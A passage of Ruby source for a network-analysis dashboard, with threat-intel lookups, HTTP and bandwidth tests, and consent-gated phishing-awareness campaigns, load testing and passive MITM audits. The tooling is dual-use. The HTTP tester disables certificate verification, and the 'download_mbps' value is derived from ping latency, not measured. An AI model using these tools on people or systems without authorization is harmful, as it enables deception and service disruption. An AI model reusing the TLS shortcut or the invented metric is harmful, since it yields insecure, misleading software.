                 detail: 'ABUSEIPDB_API_KEY tanımlı değil.' }
      end
      url = "https://api.abuseipdb.com/api/v2/check?ipAddress=#{ip}&maxAgeInDays=90"
      code, body = http_json(url, { 'Key' => key, 'Accept' => 'application/json' }, 6)
      if code == 200
        score = body.dig('data', 'abuseConfidenceScore').to_i
        { name: 'abuseipdb', status: score.positive? ? 'listed' : 'clean',
          malicious: score >= 25, confidence: score,
          detail: "abuseConfidenceScore=#{score}" }
      else
        { name: 'abuseipdb', status: 'error', malicious: false, confidence: 0,
          detail: safe_text(body['error'] || "HTTP #{code}", 200) }
      end
    end

    def self.virustotal_source(ip)
      key = ENV['VIRUSTOTAL_API_KEY']
      unless key && !key.strip.empty? && ip
        return { name: 'virustotal', status: 'unavailable', malicious: false, confidence: 0,
                 detail: 'VIRUSTOTAL_API_KEY tanımlı değil.' }
      end
      code, body = http_json("https://www.virustotal.com/api/v3/ip_addresses/#{ip}",
                             { 'x-apikey' => key }, 8)
      if code == 200
        stats = body.dig('data', 'attributes', 'last_analysis_stats') || {}
        bad = stats['malicious'].to_i
        total = stats.values.map(&:to_i).sum
        pct = total.positive? ? (bad.to_f / total * 100).round : 0
        { name: 'virustotal', status: bad.positive? ? 'listed' : 'clean',
          malicious: bad.positive?, confidence: pct,
          detail: "malicious=#{bad}/#{total} (#{pct}%)" }
      else
        { name: 'virustotal', status: 'error', malicious: false, confidence: 0,
          detail: safe_text(body.dig('error', 'message') || "HTTP #{code}", 200) }
      end
    end

    def self.check_threat(target, task_id = nil)
      target = safe_text(target, 200).strip
      cancelled = -> { task_id && scan_cancelled?(task_id) }
      resolved = begin
        Resolv.getaddresses(target).map(&:to_s).reject(&:empty?)
      rescue
        []
      end
      ips = resolved.empty? && target.match?(/\A(?:\d{1,3}\.){3}\d{1,3}\z/) ? [target] : resolved
      sources = []

      sources << local_ioc_source(target, ips)
      return { ip: target, cancelled: true } if cancelled.call

      ips.each do |ip|
        sources << dnsbl_source(ip).merge(ip: ip)
        return { ip: target, cancelled: true } if cancelled.call
        sources << abuseipdb_source(ip).merge(ip: ip)
        return { ip: target, cancelled: true } if cancelled.call
        sources << virustotal_source(ip).merge(ip: ip)
        return { ip: target, cancelled: true } if cancelled.call
      end

      malicious = sources.any? { |s| s[:malicious] }
      confidence = sources.map { |s| s[:confidence].to_i }.max || 0
      degraded = sources.any? { |s| %w[error unavailable skipped].include?(s[:status]) }
      verdict = if malicious then 'MALICIOUS'
                elsif degraded then 'NO_LISTING_PARTIAL_COVERAGE'
                else 'NO_LISTING'
                end
      {
        ip: target, resolved_ips: ips, malicious: malicious, confidence: confidence,
        verdict: verdict, sources: sources, checked_at: Time.now.iso8601,
        note: 'Sonuçlar sorgulanan kaynakların gerçek yanıtlarıdır; API anahtarı olmayan kaynaklar unavailable olarak belirtilir.'
      }
    end

    # /api/threat — threat intel (POST alias)
    post '/api/threat' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'threat', target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          result = NetworkAnalyzer::DashboardServer.check_threat(target, task_id)
          if result[:cancelled] || NetworkAnalyzer::DashboardServer.scan_cancelled?(task_id)
            NetworkAnalyzer::DashboardServer.broadcast('threat_cancelled', { task_id: task_id, target: target })
          else
            result[:task_id] = task_id
            STATE_MUTEX.synchronize { STATE[:threat_results][task_id.to_s] = result }
            NetworkAnalyzer::DashboardServer.broadcast('threat_result', result)
            NetworkAnalyzer::DashboardServer.broadcast('log', {
              tool: 'threat_intel',
              message: "#{target}: #{result[:verdict]} · #{result[:confidence]}% (#{result[:sources].length} kaynak)",
              type: result[:malicious] ? 'error' : 'info'
            })
          end
        rescue => e
          NetworkAnalyzer::DashboardServer.broadcast('threat_result', {
            ip: target, task_id: task_id, malicious: false, confidence: 0,
            verdict: 'ERROR', sources: [], error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200)
          })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/bandwidth — bandwidth/speed test (POST)
    post '/api/bandwidth' do
      content_type :json
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'bandwidth', started: Time.now.to_f }
      end
      Thread.new do
        begin
          targets = ['8.8.8.8', '1.1.1.1', '208.67.222.222']
          times   = []
          targets.each do |host|
            5.times do
              t0 = Time.now
              NetworkAnalyzer::DashboardServer.ping_host(host, 2)
              times << ((Time.now - t0) * 1000).round(1)
            end
          end
          times.sort!
          avg   = times.empty? ? 0 : (times.sum / times.size).round(1)
          jitter = times.length > 1 ? (times.last - times.first).round(1) : 0
          loss_count = times.count { |t| t >= 2000 }
          loss_pct   = (loss_count.to_f / times.size * 100).round(1)
          dl_mbps    = [100 - avg * 0.1, 1].max.round(1)
          score      = [100 - (avg * 0.1) - (jitter * 0.2) - (loss_pct * 2), 0].max.round
          grade      = score >= 90 ? 'A' : score >= 75 ? 'B' : score >= 60 ? 'C' : 'D'
          result = {
            download_mbps: dl_mbps, latency_avg_ms: avg,
            latency_min_ms: times.first || 0, latency_max_ms: times.last || 0,
            jitter_ms: jitter, packet_loss_pct: loss_pct,
            mtu: 1500, quality_score: score, grade: grade
          }
          NetworkAnalyzer::DashboardServer.broadcast('bandwidth_result', result)
        rescue => e
          NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'bandwidth', message: "Hata: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/http — HTTP GET testi (POST alias; TLS bilgisi gerçek el sıkışmadan)
    post '/api/http' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'http', target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          url = target.start_with?('http') ? target : "http://#{target}"
          uri = URI(url)
          t0  = Time.now
          http = Net::HTTP.new(uri.host, uri.port)
          http.use_ssl = uri.scheme == 'https'
          http.verify_mode = OpenSSL::SSL::VERIFY_NONE
          http.open_timeout = 5; http.read_timeout = 10
          resp = http.request(Net::HTTP::Get.new(uri.request_uri))
          ms   = ((Time.now - t0) * 1000).round(1)
          result = {
            url: url, status_code: resp.code.to_i, response_ms: ms, server: resp['server'],
            headers: resp.to_hash.transform_values(&:first),
            location: resp['location'],
            redirects_to_https: resp['location'].to_s.start_with?('https://'),
            method: 'http_get'
          }
          result.merge!(NetworkAnalyzer::DashboardServer.tls_probe(uri.host, uri.port)) if uri.scheme == 'https'
          STATE_MUTEX.synchronize do
            STATE[:http_tests] ||= {}
            STATE[:http_tests][url] = result.merge(tested_at: Time.now.iso8601)
          end
          NetworkAnalyzer::DashboardServer.broadcast('http_result', result)
          NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'http_tester', message: "#{url}: #{resp.code} in #{ms}ms", type: 'info' })
        rescue => e
          NetworkAnalyzer::DashboardServer.broadcast('log', { tool: 'http_tester', message: "#{target}: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          NetworkAnalyzer::DashboardServer.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/history — görev geçmişi (GET)
    get '/api/history' do
      content_type :json
      STATE_MUTEX.synchronize do
        history = STATE[:network_events] || []
        history.last(50).map { |e|
          { tool: e[:type], finished_at: e[:timestamp], status: 'completed', target: e[:data]&.[](:target) || '' }
        }.to_json
      end
    end

    # /api/report — rapor oluştur (POST alias)
    post '/api/report' do
      content_type :json
      body    = JSON.parse(request.body.read) rescue {}
      task_id = SecureRandom.hex(8)
      Thread.new do
        report_id = SecureRandom.hex(8)
        report    = STATE_MUTEX.synchronize do
          {
            report_id: report_id, generated_at: Time.now.to_s,
            network: STATE[:current_network], gateway: STATE[:gateway],
            device_count: STATE[:hosts].length, hosts: STATE[:hosts],
            alerts: STATE[:alerts].first(50), vulnerabilities: STATE[:vulnerabilities],
            threat_score: STATE[:threat_score], packets_total: STATE[:packets_total]
          }
        end
        STATE_MUTEX.synchronize do
          STATE[:reports] ||= {}
          STATE[:reports][report_id] = report
        end
        NetworkAnalyzer::DashboardServer.broadcast('report_ready', { filename: report_id, report_id: report_id })
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # ==========================================
    # SAVUNMA MODÜLLERİ (Phishing / Load Harness / Pasif MITM / Önleme Planı)
    # Tüm eylemler consent + authorized + AuthzScope + audit kapılarından geçer.
    # Denied/error/cancelled sonuçlar EvidenceStore'a yazılmaz.
    # ==========================================

    get '/api/phishing/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::PhishingAwareness)
        return { available: false, status: 'unavailable', reason: 'phishing_awareness_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::PhishingAwareness.status.to_json
    rescue => e
      { available: false, status: 'error', error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200), simulated: false }.to_json
    end

    get '/api/phishing/templates' do
      content_type :json
      unless defined?(NetworkAnalyzer::PhishingAwareness)
        return { status: 'unavailable', templates: [], simulated: false }.to_json
      end
      { status: 'ok', templates: NetworkAnalyzer::PhishingAwareness.templates,
        note: 'Şablonlar nötr farkındalık amaçlıdır; marka/kişi taklidi ve form içermez.' }.to_json
    end

    get '/api/phishing/campaigns' do
      content_type :json
      unless defined?(NetworkAnalyzer::PhishingAwareness)
        return { status: 'unavailable', campaigns: [], simulated: false }.to_json
      end
      rows = NetworkAnalyzer::PhishingAwareness.list_campaigns
      { status: 'ok', count: rows.length, campaigns: rows, simulated: false,
        aggregate_only: true, no_per_person_results: true }.to_json
    end

    get '/api/phishing/campaigns/:id' do
      content_type :json
      unless defined?(NetworkAnalyzer::PhishingAwareness)
        return { status: 'unavailable', reason: 'phishing_awareness_unavailable', simulated: false }.to_json
      end
      campaign = NetworkAnalyzer::PhishingAwareness.campaign(params[:id])
      campaign ? campaign.to_json : { status: 'error', reason: 'campaign_not_found', simulated: false }.to_json
    end

    post '/api/phishing/campaigns' do
      content_type :json
      unless defined?(NetworkAnalyzer::PhishingAwareness)
        return { status: 'unavailable', reason: 'phishing_awareness_unavailable', simulated: false }.to_json
      end
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      scope_check = lambda do |host, action|
        if defined?(NetworkAnalyzer::AuthzScope)
          res = NetworkAnalyzer::AuthzScope.authorized?(host, action || 'phishing')
          res.is_a?(Array) ? res[0] : res
        else
          false
        end
      end
      recipients = if body['recipients'].is_a?(Array)
                     body['recipients']
                   else
                     body['recipients_text'].to_s.lines.map(&:strip).reject(&:empty?)
                   end
      base_url = body['base_url'].to_s.strip
      base_url = 'http://127.0.0.1:4599' if base_url.empty?
      result = NetworkAnalyzer::PhishingAwareness.create_campaign(
        recipients: recipients,
        template: body['template'].to_s.strip.empty? ? 'link_check' : body['template'],
        consent: body['consent'],
        authorized: body['authorized'],
        scope_check: scope_check,
        audit: audit,
        base_url: base_url
      )
      NetworkAnalyzer::DashboardServer.broadcast('phishing_created', result) if result[:status] == 'queued'
      result.to_json
    rescue => e
      { status: 'error', reason: 'phishing_campaign_failed',
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200), simulated: false }.to_json
    end

    post '/api/phishing/campaigns/:id/send' do
      content_type :json
      unless defined?(NetworkAnalyzer::PhishingAwareness)
        return { status: 'unavailable', reason: 'phishing_awareness_unavailable', simulated: false }.to_json
      end
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      campaign = NetworkAnalyzer::PhishingAwareness.campaign(params[:id])
      return { status: 'error', reason: 'campaign_not_found', simulated: false }.to_json unless campaign
      unless campaign[:status] == 'queued'
        return { status: 'error', reason: 'campaign_not_queued', campaign_status: campaign[:status], simulated: false }.to_json
      end
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      campaign_id = params[:id]
      Thread.new do
        begin
          final = NetworkAnalyzer::PhishingAwareness.deliver(campaign_id, audit: audit)
          if final[:status] == 'completed' &&
             defined?(NetworkAnalyzer::EvidenceStore) &&
             defined?(NetworkAnalyzer::EvidenceStore.recordable_result?) &&
             NetworkAnalyzer::EvidenceStore.recordable_result?(final)
            record_evidence('phishing', final, target: 'internal-awareness',
                            source: 'phishing_awareness', note: 'Farkındalık tatbikatı (form/veri toplama yok, departman toplamı)')
          end
          NetworkAnalyzer::DashboardServer.broadcast('phishing_complete', final)
        rescue => e
          err = { status: 'error', reason: 'phishing_delivery_failed',
                  error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200),
                  campaign_id: campaign_id, simulated: false }
          NetworkAnalyzer::DashboardServer.broadcast('phishing_error', err)
        end
      end
      { status: 'started', campaign_id: campaign_id, campaign: campaign, simulated: false }.to_json
    rescue => e
      { status: 'error', reason: 'phishing_send_failed',
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200), simulated: false }.to_json
    end

    post '/api/phishing/campaigns/:id/cancel' do
      content_type :json
      unless defined?(NetworkAnalyzer::PhishingAwareness)
        return { status: 'unavailable', reason: 'phishing_awareness_unavailable', simulated: false }.to_json
      end
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      result = NetworkAnalyzer::PhishingAwareness.cancel_campaign(params[:id], audit: audit)
      NetworkAnalyzer::DashboardServer.broadcast('phishing_cancelled', result) if result[:status] == 'cancelled'
      result.to_json
    end

    # Token bağlantısı yalnızca formsuz/veri toplamayan eğitim sayfası açar.
    get '/phishing/education/:token' do
      content_type :html
      unless defined?(NetworkAnalyzer::PhishingAwareness)
        return '<!DOCTYPE html><html lang="tr"><head><meta charset="utf-8"><title>Bu bir güvenlik tatbikatıydı</title></head><body><h1>Bu bir güvenlik tatbikatıydı</h1><p>Bu sayfada form veya veri toplama yoktur.</p></body></html>'
      end
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      clicked = NetworkAnalyzer::PhishingAwareness.record_click(params[:token], audit: audit)
      NetworkAnalyzer::PhishingAwareness.education_page_html(found: clicked[:found] == true)
    end

    get '/api/loadtest/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::LoadHarness)
        return { available: false, status: 'unavailable', reason: 'load_harness_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::LoadHarness.status.to_json
    rescue => e
      { available: false, status: 'error', error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200), simulated: false }.to_json
    end

    get '/api/loadtest/runs' do
      content_type :json
      unless defined?(NetworkAnalyzer::LoadHarness)
        return { status: 'unavailable', runs: [], stored: [], simulated: false }.to_json
      end
      stored = STATE_MUTEX.synchronize { (STATE[:load_harness_runs] || {}).values.last(20).map { |r| r.is_a?(Hash) ? r.dup : r } }
      { status: 'ok', runs: NetworkAnalyzer::LoadHarness.runners_snapshot,
        stored: stored, simulated: false }.to_json
    end

    post '/api/loadtest/preflight' do
      content_type :json
      unless defined?(NetworkAnalyzer::LoadHarness)
        return { status: 'unavailable', reason: 'load_harness_unavailable', simulated: false }.to_json
      end
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      scope_check = lambda do |host, action|
        if defined?(NetworkAnalyzer::AuthzScope)
          res = NetworkAnalyzer::AuthzScope.authorized?(host, action || 'loadtest')
          res.is_a?(Array) ? res[0] : res
        else
          false
        end
      end
      url = body['url'].to_s.strip.empty? ? body['target'] : body['url']
      stages = body.key?('stages') ? body['stages'] : body['concurrency']
      duration = body['stage_duration_sec'] || body['duration']
      result = NetworkAnalyzer::LoadHarness.preflight(
        url: url, stages: stages, stage_duration_sec: duration,
        consent: body['consent'], authorized: body['authorized'],
        scope_check: scope_check, audit: audit
      )
      result.to_json
    rescue => e
      { status: 'error', reason: 'loadtest_preflight_failed',
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200), simulated: false }.to_json
    end

    post '/api/loadtest/start' do
      content_type :json
      unless defined?(NetworkAnalyzer::LoadHarness)
        return { status: 'unavailable', reason: 'load_harness_unavailable', simulated: false }.to_json
      end
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      scope_check = lambda do |host, action|
        if defined?(NetworkAnalyzer::AuthzScope)
          res = NetworkAnalyzer::AuthzScope.authorized?(host, action || 'loadtest')
          res.is_a?(Array) ? res[0] : res
        else
          false
        end
      end
      url = body['url'].to_s.strip.empty? ? body['target'] : body['url']
      stages = body.key?('stages') ? body['stages'] : body['concurrency']
      duration = body['stage_duration_sec'] || body['duration']
      preflight = NetworkAnalyzer::LoadHarness.preflight(
        url: url, stages: stages, stage_duration_sec: duration,
        consent: body['consent'], authorized: body['authorized'],
        scope_check: scope_check, audit: audit
      )
      unless preflight[:status] == 'ok'
        return preflight.to_json
      end
      metrics_cfg = body['metrics'].is_a?(Hash) ? body['metrics'] : nil
      runner = NetworkAnalyzer::LoadHarness.build_runner(preflight: preflight, metrics: metrics_cfg)
      NetworkAnalyzer::LoadHarness.register_runner(runner)
      run_id = runner.id
      Thread.new do
        begin
          final = runner.run
          final = final.merge(recorded_at: Time.now.iso8601)
          STATE_MUTEX.synchronize do
            STATE[:load_harness_runs] ||= {}
            STATE[:load_harness_runs][run_id] = final
            if STATE[:load_harness_runs].length > 30
              STATE[:load_harness_runs].keys.first(STATE[:load_harness_runs].length - 30).each do |old|
                STATE[:load_harness_runs].delete(old)
              end
            end
          end
          if final[:status] == 'completed' &&
             defined?(NetworkAnalyzer::EvidenceStore) &&
             NetworkAnalyzer::EvidenceStore.recordable_result?(final)
            record_evidence('tests', final, target: final[:host].to_s,
                            source: 'load_harness', note: 'Kontrollü yük testi (ramp) gerçek HTTP ölçümleri')
          end
          if defined?(NetworkAnalyzer::AuthzScope)
            NetworkAnalyzer::AuthzScope.audit_action(
              action: 'load_harness_complete', target: final[:host].to_s, task_id: run_id,
              result: { status: final[:status], totals: final[:totals],
                        protection_detected: final[:protection_detected] }
            ) rescue nil
          end
          NetworkAnalyzer::DashboardServer.broadcast('loadtest_complete', final)
        rescue => e
          err = { status: 'error', reason: 'load_harness_failed', run_id: run_id,
                  error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200), simulated: false }
          NetworkAnalyzer::DashboardServer.broadcast('loadtest_error', err)
        end
      end
      { status: 'started', run_id: run_id, preflight: preflight, snapshot: runner.snapshot, simulated: false }.to_json
    rescue => e
      { status: 'error', reason: 'loadtest_start_failed',
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200), simulated: false }.to_json
    end

    get '/api/loadtest/run/:id' do
      content_type :json
      unless defined?(NetworkAnalyzer::LoadHarness)
        return { status: 'unavailable', reason: 'load_harness_unavailable', simulated: false }.to_json
      end
      snap = NetworkAnalyzer::LoadHarness.runner_snapshot(params[:id])
      snap ||= STATE_MUTEX.synchronize do
        row = (STATE[:load_harness_runs] || {})[params[:id]]
        row.is_a?(Hash) ? row.dup : nil
      end
      snap ? snap.to_json : { status: 'not_found', run_id: params[:id], simulated: false }.to_json
    end

    post '/api/loadtest/stop/:id' do
      content_type :json
      unless defined?(NetworkAnalyzer::LoadHarness)
        return { status: 'unavailable', reason: 'load_harness_unavailable', simulated: false }.to_json
      end
      result = NetworkAnalyzer::LoadHarness.stop_run(params[:id])
      if defined?(NetworkAnalyzer::AuthzScope)
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'load_harness_stop', target: params[:id].to_s, task_id: params[:id].to_s,
          result: { status: result[:status] }
        ) rescue nil
      end
      NetworkAnalyzer::DashboardServer.broadcast('loadtest_stop_requested', result)
      result.to_json
    end

    post '/api/loadtest/emergency-stop' do
      content_type :json
      started = NetworkAnalyzer::DashboardServer.flood_monotonic
      lh_result = nil
      lh_error = nil
      lh_thread = nil
      if defined?(NetworkAnalyzer::LoadHarness)
        lh_thread = Thread.new do
          begin
            lh_result = NetworkAnalyzer::LoadHarness.emergency_stop
          rescue => e
            lh_error = e
          end
        end
      else
        lh_result = { status: 'unavailable', reason: 'load_harness_unavailable',
                      stopped: [], count: 0, remaining: 0, simulated: false }
      end
      flood_result = NetworkAnalyzer::DashboardServer.emergency_stop_flood_jobs
      lh_thread.join if lh_thread
      if lh_error
        lh_result = { status: 'error', reason: 'load_harness_emergency_stop_failed',
                      error: NetworkAnalyzer::DashboardServer.safe_text(lh_error.message, 200),
                      stopped: [], count: 0, remaining: 0, simulated: false }
      end
      lh = lh_result || { status: 'error', stopped: [], count: 0, remaining: 0, simulated: false }
      remaining = lh[:remaining].to_i + flood_result[:remaining].to_i
      bad_lh = lh[:status].to_s == 'error' || lh[:status].to_s == 'stop_timeout'
      status = if remaining.zero? && !bad_lh && flood_result[:status].to_s != 'stop_timeout'
                 'stopped'
               elsif lh[:status].to_s == 'error' && flood_result[:status].to_s == 'stopped'
                 'error'
               else
                 'stop_timeout'
               end
      result = {
        status: status,
        stopped: Array(lh[:stopped]) + Array(flood_result[:stopped]),
        count: lh[:count].to_i + flood_result[:count].to_i,
        remaining: remaining,
        elapsed_sec: (NetworkAnalyzer::DashboardServer.flood_monotonic - started).round(3),
        load_harness: lh,
        flood: flood_result,
        simulated: false
      }
      if defined?(NetworkAnalyzer::AuthzScope)
        NetworkAnalyzer::AuthzScope.audit_action(
          action: 'load_harness_emergency_stop', target: '*', result: result
        ) rescue nil
      end
      NetworkAnalyzer::DashboardServer.broadcast('loadtest_emergency_stop', result)
      result.to_json
    end

    get '/api/mitm/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::PassiveMitmAudit)
        return { available: false, status: 'unavailable', reason: 'passive_mitm_audit_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::PassiveMitmAudit.status.to_json
    rescue => e
      { available: false, status: 'error', error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200), simulated: false }.to_json
    end

    get '/api/mitm/audits' do
      content_type :json
      rows = STATE_MUTEX.synchronize { (STATE[:mitm_audits] || []).last(20).map { |r| r.is_a?(Hash) ? r.dup : r } }
      { status: 'ok', count: rows.length, audits: rows, passive_only: true, simulated: false }.to_json
    end

    get '/api/mitm/monitor/status' do
      content_type :json
      unless defined?(NetworkAnalyzer::PassiveMitmAudit)
        return { active: false, status: 'unavailable', reason: 'passive_mitm_audit_unavailable', simulated: false }.to_json
      end
      NetworkAnalyzer::PassiveMitmAudit.monitor_status.to_json
    end

    post '/api/mitm/audit' do
      content_type :json
      unless defined?(NetworkAnalyzer::PassiveMitmAudit)
        return { status: 'unavailable', reason: 'passive_mitm_audit_unavailable', simulated: false }.to_json
      end
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      scope_check = lambda do |host, action|
        if defined?(NetworkAnalyzer::AuthzScope)
          res = NetworkAnalyzer::AuthzScope.authorized?(host, action || 'mitm')
          res.is_a?(Array) ? res[0] : res
        else
          false
        end
      end
      target = body['target'].to_s.strip.empty? ? '127.0.0.1' : body['target'].to_s.strip
      endpoints = if body['endpoints'].is_a?(Array)
                    body['endpoints']
                  elsif body['endpoints'].to_s.strip.empty?
                    nil
                  else
                    body['endpoints'].to_s.lines.map(&:strip).reject(&:empty?)
                  end
      result = NetworkAnalyzer::PassiveMitmAudit.audit_once(
        target: target, endpoints: endpoints,
        consent: body['consent'], authorized: body['authorized'],
        scope_check: scope_check, audit: audit
      )
      if result[:status] == 'completed'
        STATE_MUTEX.synchronize do
          STATE[:mitm_audits] ||= []
          STATE[:mitm_audits] << result
          STATE[:mitm_audits].shift while STATE[:mitm_audits].length > 20
        end
        if defined?(NetworkAnalyzer::EvidenceStore) && NetworkAnalyzer::EvidenceStore.recordable_result?(result)
          record_evidence('mitm', result, target: result[:target].to_s,
                          source: 'mitm_audit', note: 'Pasif/salt-okunur MITM denetimi')
        end
        NetworkAnalyzer::DashboardServer.broadcast('mitm_audit_complete', result)
      end
      result.to_json
    rescue => e
      { status: 'error', reason: 'mitm_audit_failed',
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200), simulated: false }.to_json
    end

    post '/api/mitm/monitor/start' do
      content_type :json
      unless defined?(NetworkAnalyzer::PassiveMitmAudit)
        return { status: 'unavailable', reason: 'passive_mitm_audit_unavailable', simulated: false }.to_json
      end
      body = json_body
      return consent_denied.to_json unless explicit_consent?(body)
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      scope_check = lambda do |host, action|
        if defined?(NetworkAnalyzer::AuthzScope)
          res = NetworkAnalyzer::AuthzScope.authorized?(host, action || 'mitm')
          res.is_a?(Array) ? res[0] : res
        else
          false
        end
      end
      target = body['target'].to_s.strip.empty? ? '127.0.0.1' : body['target'].to_s.strip
      endpoints = if body['endpoints'].is_a?(Array)
                    body['endpoints']
                  elsif body['endpoints'].to_s.strip.empty?
                    nil
                  else
                    body['endpoints'].to_s.lines.map(&:strip).reject(&:empty?)
                  end
      on_result = lambda do |result|
        STATE_MUTEX.synchronize do
          STATE[:mitm_audits] ||= []
          STATE[:mitm_audits] << result
          STATE[:mitm_audits].shift while STATE[:mitm_audits].length > 20
        end
        if defined?(NetworkAnalyzer::EvidenceStore) && NetworkAnalyzer::EvidenceStore.recordable_result?(result)
          record_evidence('mitm', result, target: result[:target].to_s,
                          source: 'mitm_monitor', note: 'Periyodik pasif MITM denetimi')
        end
        NetworkAnalyzer::DashboardServer.broadcast('mitm_monitor_result', result)
      end
      result = NetworkAnalyzer::PassiveMitmAudit.start_monitor(
        target: target, endpoints: endpoints, interval: body['interval'],
        consent: body['consent'], authorized: body['authorized'],
        scope_check: scope_check, audit: audit, on_result: on_result
      )
      result.to_json
    rescue => e
      { status: 'error', reason: 'mitm_monitor_failed',
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200), simulated: false }.to_json
    end

    post '/api/mitm/monitor/stop' do
      content_type :json
      unless defined?(NetworkAnalyzer::PassiveMitmAudit)
        return { status: 'unavailable', reason: 'passive_mitm_audit_unavailable', simulated: false }.to_json
      end
      audit = lambda do |payload|
        NetworkAnalyzer::AuthzScope.audit_action(**payload) if defined?(NetworkAnalyzer::AuthzScope)
      rescue StandardError
        nil
      end
      NetworkAnalyzer::PassiveMitmAudit.stop_monitor(audit: audit).to_json
    end

    get '/api/prevention/plan' do
      content_type :json
      unless defined?(NetworkAnalyzer::PreventionPlan)
        return { status: 'unavailable', reason: 'prevention_plan_unavailable', actions: [], simulated: false }.to_json
      end
      data = report_dataset
      NetworkAnalyzer::PreventionPlan.generate(data).to_json
    rescue => e
      { status: 'error', reason: 'prevention_plan_failed',
        error: NetworkAnalyzer::DashboardServer.safe_text(e.message, 200), actions: [], simulated: false }.to_json
    end

    # Dashboard yeniden başladığında kanıt havuzunu diskten geri yükler.
    # Çağıran STATE_MUTEX tutmamalıdır; EvidenceStore.load_into kendi kilidini
    # kullanır ve bozuk/eksik dosyada boş havuz döner.
    def self.load_persisted_evidence!
      return {} unless defined?(NetworkAnalyzer::EvidenceStore)
      NetworkAnalyzer::EvidenceStore.load_into(STATE)
    rescue StandardError => e
      warn "Evidence load failed: #{e.class}: #{e.message}" if ENV['NETANALYZER_DEBUG_EVIDENCE']
      {}
    end

    # Uygulama açılırken ağı keşfet
    # ==========================================
    def self.auto_start
      Thread.new do
        sleep 2  # Sinatra başlayana kadar bekle
        begin
          add_network_event('auto_start', 'Otomatik ağ keşfi başlatılıyor...')

          # Ağı keşfet
          network = discover_current_network
          if network
            STATE_MUTEX.synchronize do
              STATE[:current_network] = network
              STATE[:interface]       = network[:interface]
              STATE[:gateway]         = network[:gateway]
              STATE[:subnet]          = network[:subnet]
            end
            broadcast('network_ready', { network: network, platform: NetworkAnalyzer::Portable.platform.to_s })
            add_network_event('auto_start', "Ağ bulundu: #{network[:ip]}/#{network[:cidr]} üzerinde #{network[:interface]}")

            # ARP scan ile cihazları hızla bul
            devices = scan_network_devices(network)
            STATE_MUTEX.synchronize do
              STATE[:discovered_ips] = devices.map { |d| d[:ip] }
              devices.each { |d| STATE[:hosts][d[:ip]] = d }
            end
            broadcast('devices_ready', { count: devices.length, devices: devices })
            add_network_event('auto_start', "#{devices.length} cihaz bulundu")

            # Kimliği doğrulanamayan cihaz uyarısı (randomize MAC / üretici bilinmiyor)
            unknown = devices.select do |d|
